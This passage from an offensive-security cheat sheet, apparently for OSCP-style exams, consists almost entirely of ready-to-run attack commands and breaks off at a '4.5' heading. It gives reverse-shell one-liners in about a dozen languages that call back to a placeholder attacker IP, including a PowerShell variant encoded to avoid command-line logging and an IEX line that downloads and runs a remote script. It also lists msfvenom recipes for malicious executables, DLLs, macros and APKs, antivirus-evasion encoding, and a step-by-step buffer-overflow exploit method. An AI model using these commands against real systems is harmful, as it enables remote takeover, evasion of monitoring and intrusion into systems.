

### Netcat Listeners (on attacker)

> [!EXAMPLE] Catching the Shell
```bash
nc -lvnp 4444                          # Basic listener
rlwrap nc -lvnp 4444                   # With arrow key support (recommended)
```

### Reverse Shell One-liners (on target)

> [!EXAMPLE] Cross-Platform One-liners
```bash
# Bash
bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1
bash -c 'bash -i >& /dev/tcp/<IP>/4444 0>&1'

# Python (Linux)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# PHP
php -r '$sock=fsockopen("<IP>",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# PowerShell (Windows)
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<IP>',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# Netcat (without -e flag)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <IP> 4444 >/tmp/f

# Windows netcat with -e
nc.exe -e cmd.exe <IP> 4444

# Ruby
ruby -rsocket -e'f=TCPSocket.open("<IP>",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# Perl
perl -e 'use Socket;$i="<IP>";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}'

# Perl (Windows)
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"<IP>:<PORT>");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>'

# Python (Windows)
python -c "import socket,subprocess;s=socket.socket();s.connect(('<IP>',4444));subprocess.call(['cmd.exe'],stdin=s,stdout=s,stderr=s)"

# Java
r = Runtime.getRuntime(); p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/<IP>/4444;cat <&5 | while read line; do $line 2>&5 >&5; done"] as String[]); p.waitFor()

# Go
echo 'package main;import("os/exec";"net");func main(){c,_:=net.Dial("tcp","<IP>:4444");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/shell.go && go run /tmp/shell.go

# PowerShell (URL encoded – avoids command line logging)
$Text = 'powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<IP>',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"'
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)
$EncodedText =[Convert]::ToBase64String($Bytes)
powershell -EncodedCommand $EncodedText

# PowerShell ConPty shell (fully interactive – supports tab completion)
#NOTE!! add 'powershell before command so system knows what it exec with'
IEX(IWR https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell <IP> 4444

# AWK
awk 'BEGIN {s = "/inet/tcp/0/<IP>/4444"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/stdin

# xterm (display forwarding)
xterm -display <IP>:1
Xnest :1  # On attacker to capture the xterm connection
```

### Shell Payload Generation with msfvenom

> [!EXAMPLE] msfvenom Payloads
```bash
# Linux ELF binary
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f elf -o shell.elf

# Windows EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o shell.exe

# Windows EXE with bad chars excluded (for buffer overflow)
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -b "\x00\x0a\x0d" -f python -v shellcode

# PHP web shell
msfvenom -p php/reverse_php LHOST=<IP> LPORT=4444 -f raw -o shell.php

# ASP web shell
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f asp -o shell.asp

# WAR file (Tomcat)
msfvenom -p java/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f war -o shell.war

# DLL (for DLL hijacking)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f dll -o malicious.dll

# MSI installer (AlwaysInstallElevated)
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f msi -o privesc.msi

# HTA file (HTML Application)
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f hta-psh -o shell.hta

# VBA macro for Office documents
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f vba -o macro.vba

# PowerShell script
msfvenom -p cmd/windows/powershell_reverse_tcp LHOST=<IP> LPORT=4444 -o shell.ps1

# Android APK
msfvenom -p android/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -o malicious.apk

# Meterpreter staged payloads (more features than shell_reverse_tcp)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o meter.exe
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f elf -o meter.elf

# Stageless payloads (more reliable through firewalls – no second connection needed)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o stageless.exe   # Already stageless
msfvenom -p windows/x64/meterpreter_reverse_https LHOST=<IP> LPORT=443 -f exe -o meter_https.exe

# Encoding to evade AV (basic – modern AV still detects this)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -e x64/xor_dynamic -i 10 -f exe -o encoded.exe
```

### Shell Upgrade (TTY Stabilisation)

> [!EXAMPLE] TTY Upgrade
```bash
# After catching a basic shell, always upgrade to a stable TTY

# Python PTY method (most reliable)
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then: Ctrl+Z  →  stty raw -echo; fg  →  reset
export TERM=xterm
export SHELL=bash
stty rows 50 cols 200    # Match your terminal size: stty size

# Alternative: use script
/usr/bin/script -qc /bin/bash /dev/null

# socat (cleanest – install first if possible)
# Attacker:
socat file:`tty`,raw,echo=0 tcp-listen:4444
# Target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<IP>:4444
```

---

## 4.4 Buffer Overflow (BOF) – x86 Windows

> [!INFO] Context
> Relevant for OSCP, eCPPT, eJPT. Follow these steps exactly in order.

> [!EXAMPLE] 8-Step BOF Methodology
```bash
# STEP 1 – Fuzzing: find crash point
# Send increasing bytes until app crashes
python3 fuzzer.py   # Custom script with while loop incrementing buffer

# STEP 2 – Create cyclic pattern to find exact EIP offset
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l <crash_length>
# Put pattern in payload, crash app, note EIP value

# STEP 3 – Find offset
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q <EIP_hex_value>

# STEP 4 – Confirm EIP control
# Set payload to: "A" * offset + "BBBB" + "C" * 100
# EIP should show 42424242

# STEP 5 – Find bad characters
# In Immunity Debugger with mona:
!mona bytearray -b "\x00"
# Send \x01-\xff (minus \x00), compare with bytearray
!mona compare -f C:\mona\<app>\bytearray.bin -a <ESP address>

# STEP 6 – Find JMP ESP in non-protected module
!mona modules              # Find module with no protections (ASLR/DEP/SafeSEH = false)
!mona jmp -r esp -cpb "\x00\x0a\x0d"   # Replace with your bad chars
# Note the address and convert to little-endian: \xaf\x11\x50\x62

# STEP 7 – Generate shellcode
msfvenom -a x86 --platform windows -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -b "\x00\x0a\x0d" -f python -v shellcode

# STEP 8 – Final exploit
# offset = "A" * <offset>
# retn = "\xaf\x11\x50\x62"   (JMP ESP address, little-endian)
# padding = "\x90" * 16       (NOP sled)
# payload = shellcode
```

---

## 4.5 